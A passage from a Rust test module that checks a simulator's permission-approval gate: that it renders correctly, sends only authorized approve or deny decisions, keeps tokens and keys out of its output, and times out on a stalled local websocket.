            assert!(out.stdout.is_empty());
            return;
        }
        if refused {
            assert!(stderr.contains("approval_blocked"));
        }
        for secret in [TOKEN, &hex::encode(DEVICE), &hex::encode(SIGNER)] {
            assert!(!stderr.contains(secret));
            assert!(!String::from_utf8_lossy(&out.stdout).contains(secret));
        }
        let mut fb = Framebuffer::new();
        render_permission_gate(&mut fb, &StatusBar::default(), &gate);
        // Compare the entire gate below the simulator's variable status bar.
        let preview = render_ascii(&fb);
        let body = preview.lines().skip(5).collect::<Vec<_>>().join("\n");
        assert!(String::from_utf8_lossy(&out.stdout).contains(&body));
    }

    #[tokio::test]
    async fn live_gate_renders_and_only_sends_authorized_decisions() {
        for (auto, blocked, session) in [
            (Some("approve"), false, Some("live-simulator")),
            (Some("approve"), false, Some("other-session")),
            (Some("deny"), false, None),
            (Some("approve"), true, None),
            (Some("deny"), true, None),
            (None, false, None),
        ] {
            tokio::time::timeout(
                Duration::from_secs(10),
                exercise_gate(auto, blocked, session),
            )
            .await
            .expect("simulator loopback timed out");
        }
    }

    #[tokio::test]
    async fn live_timeout_covers_a_stalled_websocket_upgrade() {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let url = format!("ws://{}/", listener.local_addr().unwrap());
        let mut cmd = live_command(&url, &StaticSecret::from([0x33; 32]));
        cmd.args(["--timeout-secs", "1"]);
        let client = tokio::task::spawn_blocking(move || cmd.output().unwrap());
        let out = tokio::time::timeout(Duration::from_secs(5), client)
            .await
            .unwrap()
            .unwrap();
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert_eq!(out.status.code(), Some(1));
        assert!(stderr.contains("ephemeral") && stderr.contains("timed out"));
        assert!(!stderr.contains(TOKEN));
    }
}
